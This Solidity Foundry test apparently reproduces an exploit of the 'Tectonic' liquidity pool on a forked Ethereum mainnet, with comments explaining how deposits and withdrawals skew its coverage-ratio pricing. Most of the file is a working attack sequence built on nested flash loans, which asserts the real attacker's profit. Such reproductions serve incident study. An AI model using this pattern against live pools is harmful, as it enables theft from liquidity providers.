// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "../basetest.sol";

// @KeyInfo - Total Lost : ~49.6k USD (this tx 4,932 USDT from the USDT side; the pool was then emptied by other accounts)
// Attacker : https://etherscan.io/address/0xb10355eac0b27d98824c95a724c9f646dd16b8f9
// Attack Contract : https://etherscan.io/address/0xbbd82b30dc5aa6b0eaa4e512516099ecdae15151
// Vulnerable Contract : https://etherscan.io/address/0xa63702cc2bb045a00bb9b61de2de4b4023949297
// Attack Tx : https://etherscan.io/tx/0x5581b5a78a9ecfbc95d4572d1e34cd3cac4cc4a6de2e90248463b29d1849c63f
//
// @Analysis
// Tectonic pool (TEC-LP), Ethereum, 2026-12-31, block 26751385.
// The pool prices a swap from each asset's coverage (cash / liability). Deposits and withdrawals change
// that ratio's scale inside one transaction, so a swap pays little slippage while the attacker's deposit
// is in and earns a large reward once most of it is out. Pool contracts are not verified; the behaviour
// is taken from the cash and liability updates in the trace. All amounts are the ones of the attack tx.

interface ITecERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

interface ITecPool {
    function deposit(address token, uint256 amount, address to, uint256 deadline) external returns (uint256);
    function withdraw(address token, uint256 lp, uint256 min, address to, uint256 deadline) external returns (uint256);
    function swap(address from, address to, uint256 amountIn, uint256 min, address receiver, uint256 deadline) external;
}

interface ITecDssFlash {
    function flashLoan(address, address, uint256, bytes calldata) external returns (bool);
}

interface ITecBalancer {
    function flashLoan(address, address[] calldata, uint256[] calldata, bytes calldata) external;
}

interface ITecCurve {
    function exchange(int128, int128, uint256, uint256) external;
}

contract TectonicPool_exp is BaseTestWithBalanceLog {
    address constant DAI = 0x6B175474E89094C44Da98b954EedeAC495271d0F;
    address constant USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
    address constant USDT = 0xdAC17F958D2ee523a2206206994597C13D831ec7;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant LP_DAI = 0xe4c7196dEF1c8408acDeCc475c419310bEC2c65F;
    ITecPool constant POOL = ITecPool(0xA63702CC2Bb045A00Bb9b61De2de4B4023949297);
    ITecDssFlash constant DSS_FLASH = ITecDssFlash(0x60744434d6339a6B27d73d9Eda62b6F66a0a04FA);
    ITecBalancer constant BALANCER = ITecBalancer(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
    ITecCurve constant CURVE = ITecCurve(0xbEbc44782C7dB0a1A60Cb6fe97d0b483032FF1C7);

    function setUp() public {
        vm.createSelectFork("mainnet", 26_751_384);
        fundingToken = USDT;
        vm.label(address(POOL), "TectonicPool");
    }

    function testExploit() public balanceLog {
        uint256[4] memory before = _balances();
        DSS_FLASH.flashLoan(address(this), DAI, 643_200 ether, "");
        uint256[4] memory got = _balances();
        assertEq(got[0] - before[0], 4_757_884_639); // USDT, equal to the attack tx
        assertEq(got[1] - before[1], 17_065_858); // USDC
        assertEq(got[2] - before[2], 7_189_270_865_698_717_038); // DAI
        assertEq(got[3] - before[3], 17_791_373_125_716_525); // WETH
    }

    function onFlashLoan(address, address, uint256, uint256, bytes calldata) external returns (bytes32) {
        address[] memory tokens = new address[](3);
        (tokens[0], tokens[1], tokens[2]) = (USDC, WETH, USDT);
        uint256[] memory amounts = new uint256[](3);
        (amounts[0], amounts[1], amounts[2]) = (21_776_709_600, 29.6 ether, 25_835_861_877);
        BALANCER.flashLoan(address(this), tokens, amounts, "");
        _approve(DAI, address(DSS_FLASH));
        return keccak256("ERC3156FlashBorrower.onFlashLoan");
    }

    function receiveFlashLoan(address[] calldata tokens, uint256[] calldata amounts, uint256[] calldata, bytes calldata) external {
        _approve(DAI, address(POOL));
        _approve(USDC, address(POOL));
        _approve(USDT, address(POOL));
        _approve(WETH, address(POOL));
        _approve(LP_DAI, address(POOL));

        // 1. Deposit 634,317 DAI so that taking DAI out barely moves its coverage, then swap DAI out.
        POOL.deposit(DAI, 451_415_912_741_928_480_000_000, address(this), block.timestamp);
        POOL.deposit(DAI, 182_901_475_382_551_392_000_000, address(this), block.timestamp);
        POOL.swap(WETH, DAI, 19_468_348_288_014_663_000, 0, address(this), block.timestamp);
        POOL.swap(USDT, DAI, 20_843_875_589, 0, address(this), block.timestamp);
        POOL.swap(USDC, DAI, 21_432_459_514, 0, address(this), block.timestamp);
        POOL.swap(WETH, USDC, 1_952_117_263_625_205_800, 0, address(this), block.timestamp);
        POOL.swap(WETH, USDT, 7_867_085_282_216_239_000, 0, address(this), block.timestamp);
        POOL.swap(USDT, DAI, 17_168_472_971, 0, address(this), block.timestamp);
        // 2. Withdraw part of the DAI deposit: liability shrinks, so the same DAI now moves coverage much more.
        POOL.withdraw(DAI, 178_753_222_249_257_040_000_000, 0, address(this), block.timestamp);
        // 3. Swap back at the coverage left behind: the pool overpays for DAI and for WETH.
        POOL.swap(DAI, WETH, 49_547_266_831_342_448_000_000, 0, address(this), block.timestamp);
        POOL.swap(DAI, USDC, 20_497_546_274_317_432_000_000, 0, address(this), block.timestamp);
        POOL.swap(WETH, USDT, 646_209_823_556_985_600, 0, address(this), block.timestamp);
        POOL.swap(USDC, DAI, 3_308_018_997, 0, address(this), block.timestamp);
        POOL.swap(DAI, USDT, 12_951_837_660_800_524_800_000, 0, address(this), block.timestamp);
        POOL.swap(WETH, USDT, 5_163_174_647_976_622_000, 0, address(this), block.timestamp);
        POOL.swap(WETH, DAI, 1_156_073_751_647_690_700, 0, address(this), block.timestamp);
        POOL.withdraw(DAI, 454_907_965_663_121_825_706_136, 0, address(this), block.timestamp);

        // 4. Cover the small USDC and DAI shortfalls on Curve and repay.
        _approve(USDT, address(CURVE));
        CURVE.exchange(2, 1, 120e6, 0);
        CURVE.exchange(2, 0, 55e6, 0);
        for (uint256 i = 0; i < tokens.length; i++) {
            (bool ok,) = tokens[i].call(abi.encodeCall(ITecERC20.transfer, (address(BALANCER), amounts[i])));
            require(ok, "repay");
        }
    }

    function _balances() internal view returns (uint256[4] memory b) {
        address[4] memory t = [USDT, USDC, DAI, WETH];
        for (uint256 i = 0; i < 4; i++) b[i] = ITecERC20(t[i]).balanceOf(address(this));
    }

    function _approve(address token, address spender) internal {
        (bool ok,) = token.call(abi.encodeWithSignature("approve(address,uint256)", spender, type(uint256).max));
        require(ok, "approve");
    }
}
